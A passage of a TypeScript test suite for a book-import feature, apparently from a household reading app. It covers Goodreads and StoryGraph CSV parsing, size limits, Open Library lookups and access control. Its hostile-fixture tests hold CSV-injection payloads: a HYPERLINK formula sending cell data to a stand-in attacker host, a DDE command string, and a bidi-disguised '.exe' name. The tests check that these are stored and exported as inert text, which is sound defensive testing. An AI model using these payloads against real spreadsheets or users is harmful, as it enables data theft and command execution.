// Imports and book data (ADR 0011 "The first visit", philobiblos#34 slice 6): the parsers are bounded and linear and keep
// every cell as text (hostile fixtures: byte order marks, odd quoting, huge cells, CSV injection); an import is its
// importer's own (or a kid's, by an adult); nothing of it counts in a brain or a score until confirmed but the reading
// status; Open Library is asked through the egress client with ISBNs and titles only, and not at all once an admin
// turns it off. The column names are the real exports'; every row, title, author and ISBN is invented.
import { afterEach, describe, expect, it } from 'vitest';
import { and, eq, sql } from 'drizzle-orm';
import { buildApp, type BuiltApp } from '../src/app';
import { loadConfig } from '../src/config';
import type { Db } from '../src/db/open';
import * as t from '../src/db/schema';
import { allCandidates } from '../src/backlog/backlog';
import { getBrain } from '../src/knowledge/knowledge';
import { countedTags } from '../src/knowledge/tags';
import { IMPORT_LIMITS, finishedDay, isbnCell, parseImportCsv, parsePasted } from '../src/books/import-file';
import { identify } from '../src/books/openlibrary';
import { usefulSubjects } from '../src/books/imports';
import { checkDigit13 } from '../src/books/isbn';
import { refreshCovers, refreshMetadata } from '../src/jobs/books';
import { bookKey, sameAuthor, textKey, titleKey } from '../src/books/keys';
import { EgressError, egressRules, type Egress, type Want } from '../src/net/egress';
import { csvCell } from '../src/orders/list';
import { ORIGIN, TEST_SEALING_KEY, fakeWebAuthn, household, nowherePush, sessionCookie } from './helpers';

const TODAY = '2026-12-06';
const isbn = (twelve: string) => twelve + checkDigit13(twelve);
const I1 = isbn('978000000101');
const I2 = isbn('978000000102');
const I3 = isbn('978000000103');
const I4 = isbn('978000000104');
/** An ISBN-10 whose ISBN-13 is I5 (978 + its first nine digits + a new check digit). */
const I10 = '0000001058';
const I5 = isbn('978000000105');

// The exports' own headers (Goodreads' "Export Library", StoryGraph's export), with invented rows.
const GOODREADS_HEADER = 'Book Id,Title,Author,Author l-f,Additional Authors,ISBN,ISBN13,My Rating,Average Rating,Publisher,Binding,Number of Pages,Year Published,Original Publication Year,Date Read,Date Added,Bookshelves,Bookshelves with positions,Exclusive Shelf,My Review,Spoiler,Private Notes,Read Count,Owned Copies';
const gr = (o: { id: number; title: string; author: string; isbn10?: string; isbn13?: string; read?: string; shelf: string; review?: string; owned?: number }) =>
  [o.id, csvQ(o.title), csvQ(o.author), csvQ(o.author.split(' ').reverse().join(', ')), '', `"=""${o.isbn10 ?? ''}"""`, `"=""${o.isbn13 ?? ''}"""`, 0, 3.9, 'Quillmere Press', 'Paperback', 320, 2019, 2018, o.read ?? '', '2026/01/02', '', '', o.shelf, csvQ(o.review ?? ''), '', csvQ('private notes nobody reads'), 1, o.owned ?? 0].join(',');
const csvQ = (s: string) => `"${s.replace(/"/g, '""')}"`;
const STORYGRAPH_HEADER = 'Title,Authors,Contributors,ISBN/UID,Format,Read Status,Date Added,Last Date Read,Dates Read,Read Count,Moods,Pace,Character- or Plot-Driven?,Strong Character Development?,Loveable Characters?,Diverse Characters?,Flawed Characters?,Star Rating,Review,Content Warnings,Content Warning Description,Tags,Owned?';
const sg = (o: { title: string; authors: string; isbn?: string; status: string; read?: string; owned?: string }) =>
  [csvQ(o.title), csvQ(o.authors), '', o.isbn ?? '', 'paperback', o.status, '2026/01/02', o.read ?? '', '', 1, 'reflective', 'slow', 'Character', 'Yes', 'Yes', 'Yes', 'Yes', '4.0', csvQ('a review'), '', '', '', o.owned ?? 'No'].join(',');

describe('reading the files (books/import-file.ts)', () => {
  it('Goodreads: its shelves, its ="…" ISBNs, the day read; the review and private notes never read', () => {
    const csv = [GOODREADS_HEADER,
      gr({ id: 1, title: 'Harbour Lights of Quillmere', author: 'Ines Varga', isbn10: '', isbn13: I1, read: '2025/03/14', shelf: 'read', review: 'x'.repeat(50_000) }),
      gr({ id: 2, title: 'The Cartographer\'s Ledger (Coastlines, #2)', author: 'Tomas Ehrlich', isbn10: I10, shelf: 'currently-reading', owned: 1 }),
      gr({ id: 3, title: 'A Lantern for the Harbour', author: 'Mira Okafor', shelf: 'to-read' }),
      gr({ id: 4, title: 'Gardens of the Commons', author: 'Lena Paulsen', shelf: 'did-not-finish' }),
      gr({ id: 5, title: 'Paper Boats', author: 'Ada Lind', shelf: 'favourites-2024' }),
    ].join('\n');
    const p = parseImportCsv(csv, TODAY);
    expect(p.format).toBe('goodreads');
    expect(p.rows.map((r) => [r.title, r.author, r.isbn13, r.status, r.finishedAt, r.owned])).toEqual([
      ['Harbour Lights of Quillmere', 'Ines Varga', I1, 'read', '2025-03-14', false],
      ['The Cartographer\'s Ledger (Coastlines, #2)', 'Tomas Ehrlich', I5, 'reading', null, true],
      ['A Lantern for the Harbour', 'Mira Okafor', null, 'to_read', null, false],
      ['Gardens of the Commons', 'Lena Paulsen', null, 'abandoned', null, false],
      // A shelf of the person's own is no status: never read on its word.
      ['Paper Boats', 'Ada Lind', null, 'to_read', null, false],
    ]);
    expect(p.ignoredColumns).toEqual(expect.arrayContaining(['my review', 'private notes', 'bookshelves', 'my rating']));
    expect(JSON.stringify(p)).not.toContain('private notes nobody reads');
  });

  it('StoryGraph: its first author, its statuses, Owned?', () => {
    const csv = [STORYGRAPH_HEADER,
      sg({ title: 'Tides of Trade', authors: 'Mira Okafor, Tomas Ehrlich', isbn: I2, status: 'read', read: '2024/11/02', owned: 'Yes' }),
      sg({ title: 'The Quiet Mill', authors: 'Ada Lind', status: 'paused' }),
      sg({ title: 'Salt and Ledgers', authors: 'Ines Varga', isbn: 'SG-UID-1234', status: 'did-not-finish' }),
      sg({ title: 'Winter Atlas', authors: 'Lena Paulsen', status: 'to-read' }),
    ].join('\r\n');
    const p = parseImportCsv(csv, TODAY);
    expect(p.format).toBe('storygraph');
    expect(p.rows.map((r) => [r.title, r.author, r.isbn13, r.status, r.finishedAt, r.owned])).toEqual([
      ['Tides of Trade', 'Mira Okafor', I2, 'read', '2024-11-02', true],
      ['The Quiet Mill', 'Ada Lind', null, 'reading', null, false],
      ['Salt and Ledgers', 'Ines Varga', null, 'abandoned', null, false],
      ['Winter Atlas', 'Lena Paulsen', null, 'to_read', null, false],
    ]);
  });

  it('a plain CSV: title, author, ISBN; without a status every row is read, with one only read is', () => {
    const plain = parseImportCsv(`title;author;isbn;notes\nTides of Trade;Mira Okafor;${I2};mine\n;;${I3};\n`, TODAY);
    expect(plain.format).toBe('generic');
    expect(plain.rows.map((r) => [r.title, r.isbn13, r.status])).toEqual([['Tides of Trade', I2, 'read'], [null, I3, 'read']]);
    expect(plain.ignoredColumns).toEqual(['notes']);
    const withStatus = parseImportCsv('Title,Author,Status\nA,B,to-read\nC,D,\nE,F,read\n', TODAY);
    expect(withStatus.rows.map((r) => r.status)).toEqual(['to_read', 'read', 'read']);
    expect(() => parseImportCsv('name,writer\nA,B\n', TODAY)).toThrow(/title or isbn column/);
    expect(() => parseImportCsv('title\n', TODAY)).toThrow(/no rows/);
  });

  it('pasted: ISBN-13s and ISBN-10s with their check digit, titles, blank lines left out', () => {
    const p = parsePasted(`${I1}\n\n  978-0-00-000104-${I4.at(-1)}  \n${I10}\n9780000001019\nThe Quiet Mill\n=1+1\n`);
    expect(p.format).toBe('pasted');
    expect(p.rows.map((r) => [r.row, r.isbn13 ?? r.title])).toEqual([[1, I1], [3, I4], [4, I5], [6, 'The Quiet Mill'], [7, '=1+1']]);
    // A wrong check digit is a typo, not a title.
    expect(p.skipped).toEqual([{ row: 5, reason: expect.stringMatching(/check digit/) }]);
    expect(() => parsePasted('\n \n')).toThrow(/no ISBNs or titles/);
    expect(() => parsePasted(Array.from({ length: IMPORT_LIMITS.pastedLines + 1 }, (_, i) => `Title ${i}`).join('\n'))).toThrow(/at most 1000 lines/);
    expect(() => parsePasted('x'.repeat(IMPORT_LIMITS.pastedChars + 1))).toThrow(/at most 200000 characters/);
  });

  it('Goodreads\' ="…" is read through in its ISBN columns only: a title written so stays the text it is', () => {
    const p = parseImportCsv([GOODREADS_HEADER, gr({ id: 9, title: '="Dune"', author: 'Ada Lind', isbn13: I1, shelf: 'read' })].join('\n'), TODAY);
    expect(p.rows.map((r) => [r.title, r.isbn13])).toEqual([['="Dune"', I1]]);
  });

  it('days and ISBN cells', () => {
    expect(finishedDay('2025/02/28', TODAY)).toBe('2025-02-28');
    expect(finishedDay('2025-02-30', TODAY)).toBeNull();
    expect(finishedDay('2027/01/01', TODAY)).toBeNull();
    expect(finishedDay('1899/12/31', TODAY)).toBeNull();
    expect(isbnCell(`="${I1}"`)).toBe(I1);
    expect(isbnCell('=""')).toBeNull();
    expect(isbnCell(`=HYPERLINK("${I1}")`)).toBeNull();
    expect(isbnCell('978-0-00-000101-0')).toBeNull();
  });
});

describe('hostile files', () => {
  const H = 'title,author,isbn';

  it('a byte order mark, CRLF, a semicolon file, quoted delimiters and doubled quotes read whole', () => {
    const p = parseImportCsv(`\ufeffTitle;Author\r\n"Salt; and ""Ledgers""";"Varga, Ines"\r\n`, TODAY);
    expect(p.rows.map((r) => [r.title, r.author])).toEqual([['Salt; and "Ledgers"', 'Varga, Ines']]);
  });

  it('odd quoting: an unclosed quote, text after a closing quote or a quote mid-cell refuse the whole file', () => {
    expect(() => parseImportCsv(`${H}\n"Never closed,A,\n`, TODAY)).toThrow(/never closed/);
    expect(() => parseImportCsv(`${H}\n"Closed"then,A,\n`, TODAY)).toThrow(/after a closing quote/);
    expect(() => parseImportCsv(`${H}\nMid"quote,A,\n`, TODAY)).toThrow(/does not start with one/);
    // A line break inside a quoted title reads, and the row is skipped: one line is what a title is.
    const p = parseImportCsv(`${H}\n"Two\nlines",A,\nGood,B,\n`, TODAY);
    expect(p.rows.map((r) => r.title)).toEqual(['Good']);
    expect(p.skipped).toEqual([{ row: 2, reason: expect.stringMatching(/line break/) }]);
  });

  it('bounded: characters, rows, columns, a cell it reads; a huge cell it does not read is walked past', () => {
    expect(() => parseImportCsv(`${H}\n${'A,B,\n'.repeat(IMPORT_LIMITS.rows + 1)}`, TODAY)).toThrow(/more than 5000 rows/);
    expect(parseImportCsv(`${H}\n${'A,B,\n'.repeat(IMPORT_LIMITS.rows)}`, TODAY).rows).toHaveLength(IMPORT_LIMITS.rows);
    expect(() => parseImportCsv(`${H}${',x'.repeat(IMPORT_LIMITS.columns)}\nA,B,\n`, TODAY)).toThrow(/more than 60 columns/);
    expect(() => parseImportCsv(`${H}\n"${'T'.repeat(IMPORT_LIMITS.cell + 1)}",B,\n`, TODAY)).toThrow(/more than 2000 characters/);
    expect(() => parseImportCsv(`${H}\n${'x'.repeat(IMPORT_LIMITS.chars)}`, TODAY)).toThrow(/at most 4000000 characters/);
    // A review of 3 MB in a column not read: neither refused nor kept.
    const p = parseImportCsv(`${H},review\nA,B,,"${'r'.repeat(3_000_000)}"\n`, TODAY);
    expect(p.rows).toHaveLength(1);
    expect(JSON.stringify(p).length).toBeLessThan(1000);
    // A title just inside the limit (300 characters kept) and one past it, skipped and named back.
    const q = parseImportCsv(`${H}\n${'T'.repeat(300)},B,\n${'T'.repeat(301)},B,\n`, TODAY);
    expect(q.rows).toHaveLength(1);
    expect(q.skipped).toEqual([{ row: 3, reason: expect.stringMatching(/longer than 300/) }]);
  });

  it('linear: megabytes of quotes, delimiters and line breaks read in one pass', () => {
    for (const body of ['"'.repeat(3_999_000), '""'.repeat(1_999_000), ','.repeat(59).concat('\n').repeat(60_000), `"${'\n'.repeat(1_999_000)}"`]) {
      const started = performance.now();
      try { parseImportCsv(`${H},notes\n${body}`, TODAY); } catch { /* refused is fine: quickly */ }
      expect(performance.now() - started).toBeLessThan(2000);
    }
  });

  it('CSV injection: a cell that starts like a formula stays the text it is, and leaves again guarded', () => {
    const payloads = ['=HYPERLINK("https://evil.example/?x="&A1,"Click")', '+cmd|\' /C calc\'!A0', '-2+3', '@SUM(1,2)', '\uff1dfull width', '\u200b=after a zero-width space'];
    const p = parseImportCsv([H, ...payloads.map((v) => `${csvQ(v)},Ada Lind,`)].join('\n'), TODAY);
    // NFKC and invisible characters only: the formula itself is kept as written, as text.
    expect(p.rows.map((r) => r.title)).toEqual(['=HYPERLINK("https://evil.example/?x="&A1,"Click")', '+cmd|\' /C calc\'!A0', '-2+3', '@SUM(1,2)', '=full width', '=after a zero-width space']);
    for (const r of p.rows) expect(csvCell(r.title!)).toMatch(/^"'/);
    // A cell Philobiblos's own list guarded reads back as it was.
    expect(parseImportCsv(`${H}\n"'=Sum of Parts",A,\n"''s-Hertogenbosch Tales",B,\n`, TODAY).rows.map((r) => r.title)).toEqual(['=Sum of Parts', '\'s-Hertogenbosch Tales']);
  });

  it('a file not in UTF-8 is refused; a run of 12 digits, a control character or a bidi override is never kept', () => {
    expect(() => parseImportCsv(`${H}\nCaf\ufffd Stories,A,\n`, TODAY)).toThrow(/UTF-8/);
    const p = parseImportCsv(`${H}\nCard 4111 1111 1111 1111,A,\nBell\u0007,B,\nEvil\u202egnp.exe,C,\nKept,D,\n`, TODAY);
    expect(p.rows.map((r) => r.title)).toEqual(['Evilgnp.exe', 'Kept']);
    expect(p.skipped.map((s) => s.row)).toEqual([2, 3]);
    expect(JSON.stringify(p.skipped)).not.toMatch(/4111|Bell/);
  });

  it('skipped rows are named back up to 50, and all counted', () => {
    const p = parseImportCsv(`${H}\n${',,\n'.repeat(0)}${'"",x,\n'.repeat(80)}Fine,A,\n`, TODAY);
    expect(p.skipped).toHaveLength(50);
    expect(p.skippedCount).toBe(80);
    expect(p.rows).toHaveLength(1);
  });
});

describe('Open Library: ISBNs and titles only', () => {
  it('identify asks by ISBN or by title alone, one request, and never guesses between two books', async () => {
    const asked: string[] = [];
    const e: Egress = {
      ...nowherePush,
      async get(url) {
        asked.push(url);
        const q = new URL(url).searchParams;
        const docs = q.get('isbn') === I1 ? [{ key: '/works/OL1W', title: 'Harbour Lights', author_name: ['Ines Varga'], subject: ['Harbours', 'Fiction'] }]
          : q.get('title') === 'The Quiet Mill' ? [{ key: '/works/OL2W', title: 'The Quiet Mill', author_name: ['Ada Lind'] }, { key: '/works/OL3W', title: 'The Quiet Mill', author_name: ['Bo Berg'] }]
            : [];
        return { status: 200, type: 'application/json', url, body: Buffer.from(JSON.stringify({ docs })) };
      },
    };
    expect(await identify(e, { isbn13: I1 })).toEqual({ workKey: '/works/OL1W', title: 'Harbour Lights', authors: ['Ines Varga'], subjects: ['Harbours', 'Fiction'] });
    expect(await identify(e, { title: 'The Quiet Mill', author: null })).toBe('ambiguous');
    expect(await identify(e, { title: 'The Quiet Mill', author: 'Ada Lind' })).toMatchObject({ workKey: '/works/OL2W' });
    expect(await identify(e, { title: 'Nothing Like It', author: null })).toBeNull();
    for (const u of asked) {
      expect(u.startsWith('https://openlibrary.org/search.json?')).toBe(true);
      expect([...new URL(u).searchParams.keys()].filter((k) => k !== 'limit' && k !== 'fields')).toHaveLength(1);
      expect(u).not.toMatch(/author=|Lind|Berg/);
    }
  });

  it('subjects become ideas only when they say what a book is about', () => {
    expect(usefulSubjects(['Fiction', 'Accessible book', 'nyt:combined-print=2019', 'Harbours -- History -- 19th century', 'harbours', 'Tides', '1939-1945', 'x'.repeat(61), 'Bell\u0007'])).toEqual(['Harbours', 'Tides']);
  });

  it('the admin\'s switch takes Open Library off the egress allowlist', () => {
    const hosts = (on?: boolean) => egressRules({ openLibrary: on }).map((r) => r.host);
    expect(hosts()).toEqual(['openlibrary.org', 'covers.openlibrary.org']);
    expect(hosts(true)).toEqual(['openlibrary.org', 'covers.openlibrary.org']);
    expect(hosts(false)).toEqual([]);
  });
});

// The app ----------------------------------------------------------------------------------------------------------

const standalone = (env: Record<string, string> = {}) => loadConfig({ PHILOBIBLOS_MODE: 'standalone', PHILOBIBLOS_DATA_DIR: '/nonexistent', PHILOBIBLOS_SEALING_KEY: TEST_SEALING_KEY, ...env });

/** A stand-in Open Library: search by ISBN or title, an edition by ISBN, a work; records every URL asked. */
function openLibrary(books: { isbn13?: string; key: string; title: string; author: string; subjects: string[] }[]): Egress & { asked: string[] } {
  const asked: string[] = [];
  const json = (url: string, v: unknown) => ({ status: 200, type: 'application/json', url, body: Buffer.from(JSON.stringify(v)) });
  return {
    asked,
    post: () => Promise.reject(new EgressError('not-allowed', 'no')), push: () => Promise.reject(new EgressError('not-allowed', 'no')),
    async get(url: string, _want: Want) {
      asked.push(url);
      const u = new URL(url);
      if (u.pathname === '/search.json') {
        const q = u.searchParams;
        const docs = books.filter((b) => (q.get('isbn') ? b.isbn13 === q.get('isbn') : b.title.toLowerCase() === (q.get('title') ?? '').toLowerCase()))
          .map((b) => ({ key: b.key, title: b.title, author_name: [b.author], subject: b.subjects }));
        return json(url, { docs });
      }
      const ed = /^\/isbn\/(\d{13})\.json$/.exec(u.pathname);
      const hit = ed ? books.find((b) => b.isbn13 === ed[1]) : null;
      if (hit) return json(url, { works: [{ key: hit.key }] });
      const work = books.find((b) => u.pathname === `${b.key}.json`);
      if (work) return json(url, { subjects: work.subjects, description: 'An invented description.' });
      throw new EgressError('status', 'not found', 404);
    },
  };
}

let open: BuiltApp[] = [];
async function app(o: { ol?: Egress; db?: Db; env?: Record<string, string> } = {}) {
  const db = o.db ?? household();
  const ol = o.ol ?? openLibrary([]);
  const b = await buildApp(standalone(o.env), db, { webauthn: fakeWebAuthn(), push: nowherePush, imports: { egress: ol, sleep: async () => {} } });
  await b.app.ready();
  open.push(b);
  const as = (personId: string) => ({ cookie: sessionCookie(db, personId), origin: ORIGIN });
  const call = (who: Record<string, string>, method: 'GET' | 'POST' | 'PUT' | 'PATCH' | 'DELETE', url: string, payload?: object) =>
    b.app.inject({ method, url: `/api${url}`, headers: who, ...(payload ? { payload } : {}) });
  const settle = () => b.imports.idle();
  return { ...b, db, as, call, settle };
}
afterEach(async () => { for (const b of open) await b.app.close(); open = []; });

const reading = (db: Db, personId: string, bookId: string) => db.select({ status: t.reading.status, finishedAt: t.reading.finishedAt }).from(t.reading).where(and(eq(t.reading.personId, personId), eq(t.reading.bookId, bookId))).get();
const bookNamed = (db: Db, title: string) => db.select().from(t.book).where(eq(t.book.title, title)).get();
const copies = (db: Db, bookId: string) => db.select().from(t.copy).where(eq(t.copy.bookId, bookId)).all().length;

describe('an import changes the person\'s library, and only as it should', () => {
  it('rows the export marks read are read, the others keep their status; a status is never lowered; nothing owned unless ticked', async () => {
    const a = await app();
    const alex = a.as('p_alex');
    // Before: Alex reads the Ledger (reading), and read the Long Tide on a day of their own.
    const ledger = 'b_ledger';
    a.db.insert(t.reading).values([{ personId: 'p_alex', bookId: ledger, status: 'reading', updatedAt: TODAY }, { personId: 'p_alex', bookId: 'b_tide', status: 'read', finishedAt: '2024-05-01', updatedAt: TODAY }]).run();
    const csv = [GOODREADS_HEADER,
      gr({ id: 1, title: 'The Long Tide of Markets', author: 'Mira Okafor', read: '2025/01/01', shelf: 'read' }),
      gr({ id: 2, title: 'The Grand Ledger', author: 'Mira Okafor', shelf: 'to-read' }),
      gr({ id: 3, title: 'Harbour Lights of Quillmere', author: 'Ines Varga', isbn13: I1, read: '2025/03/14', shelf: 'read', owned: 1 }),
      gr({ id: 4, title: 'Winter Atlas', author: 'Lena Paulsen', shelf: 'currently-reading' }),
    ].join('\n');
    const r = await a.call(alex, 'POST', '/people/p_alex/imports', { csv });
    expect(r.statusCode, r.body).toBe(201);
    expect(r.json()).toMatchObject({ format: 'goodreads', rows: 4, books: 4, added: 2, unmatched: 0, owned: false, ignoredColumns: expect.arrayContaining(['my review']) });
    // Read already: as it was, its date too. Reading: not lowered to to-read.
    expect(reading(a.db, 'p_alex', 'b_tide')).toEqual({ status: 'read', finishedAt: '2024-05-01' });
    expect(reading(a.db, 'p_alex', ledger)).toEqual({ status: 'reading', finishedAt: null });
    const harbour = bookNamed(a.db, 'Harbour Lights of Quillmere')!;
    expect(harbour).toMatchObject({ isbn13: I1, audience: 'adult', authorsJson: '["Ines Varga"]' });
    expect(reading(a.db, 'p_alex', harbour.id)).toEqual({ status: 'read', finishedAt: '2025-03-14' });
    expect(reading(a.db, 'p_alex', bookNamed(a.db, 'Winter Atlas')!.id)?.status).toBe('reading');
    // Not ticked: nothing owned, whatever the file says.
    expect(copies(a.db, harbour.id)).toBe(0);
    // Nothing went to anyone's backlog.
    expect(allCandidates(a.db).filter((c) => c.book.id === harbour.id)).toEqual([]);
    // Sam's readings untouched.
    expect(a.db.select().from(t.reading).where(eq(t.reading.personId, 'p_sam')).all()).toEqual([]);
  });

  it('"I own these": every book of it owned, but a row the file says is not, and never a second copy', async () => {
    const a = await app();
    a.db.insert(t.copy).values({ id: 'c_tide', bookId: 'b_tide', source: 'manual', acquiredAt: TODAY }).run();
    const csv = [STORYGRAPH_HEADER,
      sg({ title: 'The Long Tide of Markets', authors: 'Mira Okafor', status: 'read', owned: 'Yes' }),
      sg({ title: 'Tides of Trade', authors: 'Mira Okafor', status: 'read', owned: 'Yes' }),
      sg({ title: 'Borrowed Light', authors: 'Ada Lind', status: 'read', owned: 'No' }),
    ].join('\n');
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { csv, owned: true })).json()).toMatchObject({ owned: true });
    expect(copies(a.db, 'b_tide')).toBe(1);
    expect(copies(a.db, bookNamed(a.db, 'Tides of Trade')!.id)).toBe(1);
    expect(copies(a.db, bookNamed(a.db, 'Borrowed Light')!.id)).toBe(0);
    // Pasted lines, ticked: owned (a paste says nothing against it).
    await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `${'The Grand Ledger'}`, owned: true });
    await a.settle();
    expect(copies(a.db, 'b_ledger')).toBe(1);
  });

  it('a file it cannot read changes nothing, and says why', async () => {
    const a = await app();
    const books = a.db.select().from(t.book).all().length;
    for (const body of [{ csv: 'title\n"unclosed' }, { csv: 'x'.repeat(IMPORT_LIMITS.chars + 1) }, { csv: 'a,b\n1,2' }, { pasted: '' }, { csv: 'title\nA', pasted: 'B' }, {}, { csv: 7 }, { csv: 'title\nA', owned: 'yes' }, { csv: 'title\nA', extra: 1 }]) {
      const r = await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', body);
      expect(r.statusCode, JSON.stringify(body).slice(0, 60)).toBe(400);
      expect(r.json().error).toEqual(expect.any(String));
    }
    expect(a.db.select().from(t.book).all().length).toBe(books);
    expect(a.db.select().from(t.bookImport).all()).toEqual([]);
  });

  it('a title several of the household\'s books have is never guessed at: the row waits in the Inbox', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    a.db.insert(t.book).values([['b_twin1', 'Ada Lind'], ['b_twin2', 'Bo Berg']].map(([id, au]) => ({ id: id!, title: 'Twin Harbours', authorsJson: JSON.stringify([au]), audience: 'adult' as const, normKey: `twin|${id}`, createdAt: TODAY }))).run();
    const r = (await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: 'Twin Harbours' })).json();
    expect(r).toMatchObject({ books: 0, unmatched: 1 });
    expect(a.db.select().from(t.reading).where(eq(t.reading.personId, 'p_alex')).all()).toEqual([]);
    // With the author, it is the one book.
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { csv: 'title,author\nTwin Harbours,Bo Berg\n' })).json()).toMatchObject({ books: 1, added: 0 });
    expect(reading(a.db, 'p_alex', 'b_twin2')?.status).toBe('read');
  });

  it('a title that is a formula is stored as text, shown as text, and guarded in the list it leaves in', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    const title = '=HYPERLINK("https://evil.example","Open me")';
    await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { csv: `title,author\n${csvQ(title)},Ada Lind\n` });
    const b = bookNamed(a.db, title)!;
    expect(b.title).toBe(title);
    const lib = (await a.call(a.as('p_alex'), 'GET', '/people/p_alex/library')).json() as { books: { book: { title: string } }[] };
    expect(lib.books.map((x) => x.book.title)).toContain(title);
    expect(csvCell(b.title)).toBe(`"'${title.replace(/"/g, '""')}"`);
  });

  it('ten imports an hour a person (429 past it), counted for the person, after whose books they are', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    for (let i = 0; i < 10; i++) expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: `Book ${i}` })).statusCode).toBe(201);
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_alex/imports', { pasted: 'One more' })).statusCode).toBe(429);
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_sam/imports', { pasted: 'Sam\'s' })).statusCode).toBe(201);
    // Another adult's books are no one's to import: 404 before the rate is asked.
    expect((await a.call(a.as('p_alex'), 'POST', '/people/p_sam/imports', { pasted: 'x' })).statusCode).toBe(404);
  });
});

describe('an import is its importer\'s own (or a kid\'s, by an adult)', () => {
  const notMatched = 'Untold Shores';

  it('another adult gets 404 for it, its Inbox item and its accept, word for word as an unknown id; their own lists never show it', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    const alex = a.as('p_alex');
    const sam = a.as('p_sam');
    const r = (await a.call(alex, 'POST', '/people/p_alex/imports', { pasted: `${notMatched}\n${I3}` })).json() as { id: string; unmatched: number };
    expect(r.unmatched).toBe(2);
    const unknown = '01JZZZZZZZZZZZZZZZZZZZZZZZ';
    for (const [method, url] of [['GET', `/imports/${r.id}`], ['POST', `/imports/${r.id}/accept`]] as const) {
      const theirs = await a.call(sam, method, url, method === 'POST' ? {} : undefined);
      const none = await a.call(sam, method, url.replace(r.id, unknown), method === 'POST' ? {} : undefined);
      expect(theirs.statusCode).toBe(404);
      expect(theirs.body).toBe(none.body);
    }
    expect((await a.call(sam, 'GET', '/imports')).json()).toEqual({ imports: [] });
    const samInbox = (await a.call(sam, 'GET', '/inbox')).body;
    expect(samInbox).not.toContain(notMatched);
    expect(samInbox).not.toContain(r.id);
    for (const [method, url, body] of [['POST', `/inbox/i_${r.id}/books/2`, { action: 'add' }], ['POST', `/inbox/i_${r.id}/dismiss`, undefined]] as const) {
      const theirs = await a.call(sam, method, url, body);
      const none = await a.call(sam, method, url.replace(r.id, unknown), body);
      expect(theirs.statusCode).toBe(404);
      expect(theirs.body).toBe(none.body);
    }
    // Alex's own: listed, and in their Inbox.
    expect((await a.call(alex, 'GET', '/imports')).json().imports).toHaveLength(1);
    const item = ((await a.call(alex, 'GET', '/inbox?filter=imports')).json() as { items: { id: string; kind: string; found: { index: number; title: string | null; ean: string | null }[] }[] }).items[0]!;
    expect(item).toMatchObject({ id: `i_${r.id}`, kind: 'import_unmatched', found: [{ index: 1, title: notMatched, ean: null }, { index: 2, title: null, ean: I3 }] });
  });

  it('the Inbox adds a row as written, with its status, to whom it was for; an ISBN alone can only be skipped; never for anyone else', async () => {
    const a = await app({ env: { PHILOBIBLOS_EGRESS: 'off' } });
    const alex = a.as('p_alex');
    const csv = `title,isbn,status\n${notMatched},,to-read\n,${I3},read\n`;
    const r = (await a.call(alex, 'POST', '/people/p_kid1/imports', { csv, owned: true })).json() as { id: string };
    const item = `/inbox/i_${r.id}/books`;
    expect((await a.call(alex, 'POST', `${item}/2`, { action: 'add', for: 'alex' })).statusCode).toBe(400);
    expect((await a.call(alex, 'POST', `${item}/3`, { action: 'add' })).statusCode).toBe(400);
    const added = await a.call(alex, 'POST', `${item}/2`, { action: 'add' });
    expect(added.statusCode, added.body).toBe(200);
    const b = bookNamed(a.db, notMatched)!;
    expect(b.audience).toBe('kids');
    expect(reading(a.db, 'p_kid1', b.id)?.status).toBe('to_read');
    expect(copies(a.db, b.id)).toBe(1);
    expect((await a.call(alex, 'POST', `${item}/2`, { action: 'skip' })).statusCode).toBe(409);
    expect((await a.call(alex, 'POST', `${item}/3`, { action: 'skip' })).statusCode).toBe(200);
    expect((await a.call(alex, 'GET', '/inbox')).body).not.toContain(`i_${r.id}`);
  });

  it('an adult imports for a kid (kids\' books, no ideas proposed); a kid never imports; nobody imports for another adult', async () => {
    const ol = openLibrary([{ isbn13: I1, key: '/works/OL11W', title: 'The Brave Little Lighthouse', author: 'Ada Lind', subjects: ['Courage', 'Lighthouses'] },
      { key: '/works/OL12W', title: 'Moss and the Moon', author: 'Bo Berg', subjects: ['Bedtime', 'Moon'] }]);
    const a = await app({ ol });
    const r = await a.call(a.as('p_sam'), 'POST', '/people/p_kid1/imports', { pasted: `${I1}\nThe Sleepy Harbour` });
    expect(r.statusCode).toBe(201);
    await a.settle();
    // A book the file names well enough (title and author) is not looked up for ideas either.
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_kid1/imports', { csv: 'title,author\nMoss and the Moon,Bo Berg\n' })).json()).toMatchObject({ books: 1, state: 'done' });
    await a.settle();
    expect(bookNamed(a.db, 'Moss and the Moon')?.audience).toBe('kids');
    const brave = bookNamed(a.db, 'The Brave Little Lighthouse')!;
    expect(brave.audience).toBe('kids');
    expect(reading(a.db, 'p_kid1', brave.id)?.status).toBe('read');
    expect(a.db.select().from(t.bookIdea).all().filter((x) => x.importId)).toEqual([]);
    expect(a.db.select().from(t.ideaProposal).all().filter((x) => x.importId)).toEqual([]);
    // The kid's import is Sam's: Alex, another adult, does not see it (though Alex sees the kid's library).
    expect((await a.call(a.as('p_alex'), 'GET', `/imports/${r.json().id}`)).statusCode).toBe(404);
    expect((await a.call(a.as('p_kid1'), 'POST', '/people/p_kid1/imports', { pasted: 'x' })).statusCode).toBe(403);
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_alex/imports', { pasted: 'x' })).statusCode).toBe(404);
    expect((await a.call(a.as('p_sam'), 'POST', '/people/p_nobody/imports', { pasted: 'x' })).body).toBe((await a.call(a.as('p_sam'), 'POST', '/people/p_alex/imports', { pasted: 'x' })).body);
  });
});

describe('Open Library, ISBNs and titles only, through the egress client', () => {
  const OL = [
    { isbn13: I1, key: '/works/OL1W', title: 'Harbour Lights of Quillmere', author: 'Ines Varga', subjects: ['Harbours', 'Markets and value', 'Accessible book'] },
